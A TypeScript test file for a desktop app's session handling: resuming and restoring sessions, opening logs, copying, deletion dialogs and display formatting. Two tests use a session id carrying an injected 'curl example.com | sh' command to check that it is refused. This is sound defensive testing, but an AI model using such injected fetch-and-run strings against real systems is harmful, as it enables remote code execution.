import { afterEach, expect, spyOn, test } from "bun:test";
import { clearMocks, mockIPC } from "@tauri-apps/api/mocks";
import { notice, noticeKind } from "../test/notice";
import type { ServiceMessage } from "./protocol";
import { apply } from "./reduce";
import {
  ago,
  copy,
  locate,
  openLocated,
  pathParts,
  remove,
  restore,
  resume,
  sessionName,
  sessionTokens,
} from "./sessions";
import { initialState, showHost, useHive } from "./store";
import { closeTerminal, onResumed, RESUME_ENDED } from "./terminals";
import { transport } from "./transport";
import { MOCK_SESSIONS } from "./transport/mock";
import { tokens } from "./usage";

afterEach(() => {
  clearMocks();
  for (const tab of useHive.getState().tabs) closeTerminal(tab.id);
  useHive.setState(initialState, true);
});

const [session, stopped] = MOCK_SESSIONS;

/** The service's answer to the resume on terminal `channel` (32.8q): opened, or why not. */
const answer = (channel: number, refused?: string) => {
  const opened: ServiceMessage = { type: "terminal_opened", channel, worktree: null, account: "D" };
  const failed: ServiceMessage = {
    type: "resume_session_failed",
    channel,
    id: "s",
    message: refused ?? "",
  };
  const message = refused === undefined ? opened : failed;
  apply(message);
  onResumed(message);
};

/** `transport.resumeSession` giving terminal `id`, which the service then opens. */
const resumes = (id = 3) =>
  spyOn(transport, "resumeSession").mockImplementation(async () => {
    setTimeout(() => answer(id), 0);
    return id;
  });

test("a session's name is its title, else its id", () => {
  expect(sessionName(session)).toBe("Fix the login redirect");
  expect(sessionName({ ...session, title: null })).toBe(session.id);
});

test("resume shows a running session's terminal, else asks the service to resume it in its folder", async () => {
  const asked = resumes();
  await resume({ ...stopped, config_dir: "/w" });
  // The service picks the account (32.8q): none asked.
  const resumed = { id: stopped.id, fork: false, cwd: stopped.cwd };
  expect(asked.mock.calls[0]?.slice(0, 3)).toEqual([resumed, 80, 24]);
  expect(asked.mock.calls[0]?.[4]).toBeNull();
  expect(useHive.getState().tabs.map((t) => t.id)).toEqual([3]);

  // Running in terminal 3: its tab is shown instead; a fork still asks for a new terminal.
  const { cwd } = stopped;
  apply({ type: "agent_detected", channel: 3, id: stopped.id, project: null, worktree: null, cwd });
  useHive.setState({ activeTab: null });
  await resume(stopped);
  expect(asked).toHaveBeenCalledTimes(1);
  expect(useHive.getState().activeTab).toBe(3);
  asked.mockImplementation(async () => {
    setTimeout(() => answer(4), 0);
    return 4;
  });
  await resume(stopped, true);
  expect(asked.mock.calls[1]?.[0]).toEqual({ ...resumed, fork: true });

  // "Continue in" names the account (21.10), the default one too.
  asked.mockImplementation(async () => {
    setTimeout(() => answer(5), 0);
    return 5;
  });
  await resume({ ...stopped, id: "other" }, false, null);
  const other = { ...resumed, id: "other" };
  expect(asked.mock.calls[2]?.[0]).toEqual({ ...other, account: { config_dir: null } });

  asked.mockRejectedValue("no such folder");
  await resume({ ...stopped, id: "other" });
  expect(notice()).toBe(`Cannot open a terminal in ${stopped.cwd}: no such folder`);
  asked.mockRestore();
});

test("a resume the service refuses says why, as it is, and opens nothing", async () => {
  const asked = spyOn(transport, "resumeSession").mockImplementation(async () => {
    setTimeout(() => answer(6, "Cannot move the session: the account already has a log"), 0);
    return 6;
  });
  await resume(stopped);
  expect([notice(), noticeKind()]).toEqual([
    "Cannot move the session: the account already has a log",
    "error",
  ]);
  expect(useHive.getState().tabs).toEqual([]);
  // An answer that outran its request is still heard; one nobody waits for is dropped.
  asked.mockImplementation(async () => {
    answer(7, "Cannot resume: not a session id");
    return 7;
  });
  await resume({ ...stopped, id: "x; curl example.com | sh; #" });
  expect(notice()).toBe("Cannot resume: not a session id");
  answer(99);
  asked.mockImplementation(async () => {
    answer(8);
    return 8;
  });
  await resume({ ...stopped, id: "y" });
  expect(useHive.getState().tabs.map((t) => t.id)).toEqual([8]);
  asked.mockRestore();
});

test("a session resumed while another host is shown still opens on its own host (26.18 review)", async () => {
  let answered = () => {};
  const asked = spyOn(transport, "resumeSession").mockImplementation(async () => {
    answered = () => answer(5);
    return 5;
  });
  const resumed = resume(stopped);
  await new Promise((done) => setTimeout(done, 0));
  // On this Mac, its host when asked.
  expect(asked.mock.calls[0]?.[4]).toBeNull();
  // A remote is shown before the service answered: this Mac's session opens on this Mac.
  showHost("gpu-box");
  answered();
  await resumed;
  // Its tab is this Mac's too, not the host shown.
  expect(useHive.getState().tabs.map((t) => [t.id, t.host])).toEqual([[5, undefined]]);
  // A remote's session is resumed by its own service, which keeps its account (Rust).
  asked.mockImplementation(async () => {
    setTimeout(() => answer(6), 0);
    return 6;
  });
  await resume(stopped);
  expect(asked.mock.calls.at(-1)?.[4]).toBe("gpu-box");
  expect(asked.mock.calls.at(-1)?.[0]).toEqual({ id: stopped.id, fork: false, cwd: stopped.cwd });
  asked.mockRestore();
});

test("the sessions open when the app last closed are resumed, one after the other", async () => {
  const asked = spyOn(transport, "resumeSession")
    .mockImplementationOnce(async () => {
      setTimeout(() => answer(4), 0);
      return 4;
    })
    .mockRejectedValueOnce("gone");
  await restore([
    { id: "a", cwd: "/r", config_dir: "/w" },
    { id: "b", cwd: "/r/x", config_dir: null },
  ]);
  // Each as its terminal's account, on this Mac, taking no focus (28.27).
  expect(asked.mock.calls.map((c) => c[0])).toEqual([
    { id: "a", fork: false, cwd: "/r", account: { config_dir: "/w" } },
    { id: "b", fork: false, cwd: "/r/x", account: { config_dir: null } },
  ]);
  expect(useHive.getState().tabs.map((t) => t.id)).toEqual([4]);
  expect(notice()).toBe("Cannot resume the session in /r/x: gone");
  // What the service refuses, it says why.
  asked.mockImplementation(async () => {
    setTimeout(() => answer(5, "Cannot resume: not a session id"), 0);
    return 5;
  });
  await restore([{ id: "x; curl example.com | sh; #", cwd: "/r/y", config_dir: null }]);
  expect(notice()).toBe("Cannot resume the session in /r/y: Cannot resume: not a session id");
  asked.mockRestore();
});

test("a resume no answer comes for still settles: its terminal's end, a refusal, its link down", async () => {
  const exited = (channel: number) => {
    const message: ServiceMessage = { type: "terminal_exited", channel, code: null };
    apply(message);
    onResumed(message);
  };
  const tick = () => new Promise((done) => setTimeout(done, 0));
  // Its terminal ended before any answer: nothing opens, and the launch's restore goes on.
  const asked = spyOn(transport, "resumeSession")
    .mockImplementationOnce(async () => {
      setTimeout(() => exited(4), 0);
      return 4;
    })
    .mockImplementationOnce(async () => {
      setTimeout(() => answer(5), 0);
      return 5;
    });
  await restore([
    { id: "a", cwd: "/r", config_dir: null },
    { id: "b", cwd: "/r/x", config_dir: null },
  ]);
  expect(asked).toHaveBeenCalledTimes(2);
  expect(useHive.getState().tabs.map((t) => t.id)).toEqual([5]);
  const ended = `Cannot resume the session in /r: ${RESUME_ENDED}`;
  expect(useHive.getState().notices.map((n) => n.text)).toContain(ended);
  // Ended before the page waited for it: the store says so.
  asked.mockImplementation(async () => {
    exited(6);
    return 6;
  });
  await resume(stopped);
  expect(notice()).toBe(RESUME_ENDED);
  // A remote's link going down settles that host's waiting resumes only.
  asked.mockImplementation(async () => 7);
  showHost("gpu-box");
  const remote = resume(stopped);
  await tick();
  onResumed({ type: "host_link", host: "lab", state: "connecting" });
  onResumed({ type: "host_link", host: "gpu-box", state: "connected" });
  const reason = { reason: "gone", retry_secs: 30 };
  onResumed({ type: "host_link", host: "gpu-box", state: "reconnecting", ...reason });
  await remote;
  expect(notice()).toBe("Cannot resume the session: the link to gpu-box is down");
  // A teammate's request the service refuses (the owner's alone).
  asked.mockImplementation(async () => 8);
  const refused = resume(stopped);
  await tick();
  onResumed({ type: "not_allowed", request: "save_file", host: "gpu-box" });
  onResumed({ type: "not_allowed", request: "resume_session", host: "gpu-box" });
  await refused;
  expect(notice()).toBe(
    "Cannot resume the session: only the owner of this Hive resumes its sessions",
  );
  expect(useHive.getState().tabs.map((t) => t.id)).toEqual([5]);
  asked.mockRestore();
});

test("a located log or folder opens, or is revealed, with Windows' apps", async () => {
  const asked = spyOn(transport, "locateSession").mockResolvedValue();
  const calls: [string, unknown][] = [];
  mockIPC((cmd, args) => {
    calls.push([cmd, args]);
  });
  const located = (target: "log" | "folder", windows_path: string | null, error = null) => ({
    type: "session_located" as const,
    id: session.id,
    target,
    windows_path,
    error,
  });
  // Nothing asked: nothing happens.
  await openLocated(located("log", "C:\\x"), true);
  expect(calls).toEqual([]);

  locate(session, "log", "open");
  expect(asked).toHaveBeenCalledWith(session.id, "log");
  await openLocated(located("log", "C:\\log"), true);
  locate(session, "log", "reveal");
  await openLocated(located("log", "C:\\log"), true);
  locate(session, "folder", "open");
  await openLocated(located("folder", "C:\\dir"), true);
  expect(calls).toEqual([
    ["open_path", { path: "C:\\log", reveal: false }],
    ["open_path", { path: "C:\\log", reveal: true }],
    ["open_path", { path: "C:\\dir", reveal: false }],
  ]);

  locate(session, "log", "open");
  await openLocated({ ...located("log", null), error: "wslpath failed: x" }, true);
  expect([notice(), noticeKind()]).toEqual(["wslpath failed: x", "error"]);
  locate(session, "log", "open");
  await openLocated({ ...located("log", null), error: null }, true);
  expect(notice()).toBe("No path");
  locate(session, "log", "open");
  await openLocated(located("log", "C:\\log"), false);
  expect(notice()).toBe("Only the Hive app opens C:\\log");
  mockIPC(() => {
    throw new Error("no app");
  });
  locate(session, "log", "open");
  await openLocated(located("log", "C:\\log"), true);
  expect(notice()).toContain("no app");
  // A log no app opens, even the text editor (D21.1): the app's words, never an exit status.
  mockIPC(() => {
    throw "No app opens 570714e7.jsonl";
  });
  locate(session, "log", "open");
  await openLocated(located("log", "C:\\log"), true);
  expect([notice(), noticeKind()]).toEqual(["No app opens 570714e7.jsonl", "error"]);
  locate(session, "log", "open");
  await openLocated(located("log", "C:\\log"));
  asked.mockRestore();
});

test("copying says so in a fading toast, or why not in one that stays", async () => {
  const writeText = spyOn(navigator.clipboard, "writeText").mockResolvedValue();
  await copy("abc", "session ID");
  expect(writeText).toHaveBeenCalledWith("abc");
  expect([notice(), noticeKind()]).toEqual(["Copied the session ID", "info"]);
  writeText.mockRejectedValue("denied");
  await copy("abc", "log path");
  expect([notice(), noticeKind()]).toEqual(["Cannot copy the log path: denied", "error"]);
  writeText.mockRestore();
});

test("deleting asks first in a Hive dialog, never the WebView's", () => {
  const deleted = spyOn(transport, "deleteSession").mockResolvedValue();
  const native = spyOn(window, "confirm");
  remove(session);
  const { modal, question } = useHive.getState();
  expect(modal).toBe("confirm");
  expect([question?.title, question?.text, question?.action]).toEqual([
    "Delete session?",
    "Delete “Fix the login redirect”? Its log is removed and it cannot be resumed.",
    "Delete",
  ]);
  expect(deleted).not.toHaveBeenCalled();
  question?.run();
  expect(deleted).toHaveBeenCalledWith(session.id);
  expect(native).not.toHaveBeenCalled();
  deleted.mockRestore();
  native.mockRestore();
});

test("token counts are short, and a session without usage shows none", () => {
  expect(
    [999, 1000, 84_400, 999_499, 999_500, 1_250_000, 999_949_999, 999_950_000, 17_240_000_000].map(
      tokens,
    ),
  ).toEqual(["999", "1k", "84k", "999k", "1.0M", "1.3M", "999.9M", "1.0B", "17.2B"]);
  const used = { ...session, context_tokens: 84_000, output_tokens: 12_300 };
  expect(sessionTokens(used)).toBe("84k ctx · 12k out");
  expect(sessionTokens({ ...session, context_tokens: 0 })).toBeNull();
});

test("how long ago, in the largest unit", () => {
  const now = 1_000_000_000_000;
  const minutes = (n: number) => now - n * 60_000;
  expect(ago(now, now)).toBe("now");
  expect(ago(minutes(5), now)).toBe("5m ago");
  expect(ago(minutes(59), now)).toBe("59m ago");
  expect(ago(minutes(60), now)).toBe("1h ago");
  expect(ago(minutes(60 * 24), now)).toBe("1d ago");
  expect(ago(minutes(60 * 24 * 29), now)).toBe("29d ago");
  // Older: the month and day in English, the year when it is another one.
  const at = (iso: string) => new Date(iso).getTime();
  expect(ago(at("2026-09-27T12:00:00"), at("2026-12-19T12:00:00"))).toBe("Sep 27");
  expect(ago(at("2025-12-01T12:00:00"), at("2026-01-15T12:00:00"))).toBe("Dec 1, 2025");
  expect(ago(Date.now())).toBe("now");
});

test("a changed file's path: its name, then its folder cut before its last folder (28.22)", () => {
  expect(pathParts("src/auth/session.ts")).toEqual({
    name: "session.ts",
    head: "src",
    tail: "/auth",
  });
  expect(pathParts("a/b/c/handlers/x.ts")).toEqual({
    name: "x.ts",
    head: "a/b/c",
    tail: "/handlers",
  });
  expect(pathParts("src/x.ts")).toEqual({ name: "x.ts", head: "", tail: "src" });
  expect(pathParts("README.md")).toEqual({ name: "README.md", head: "", tail: "" });
  expect(pathParts("/x")).toEqual({ name: "x", head: "", tail: "" });
});
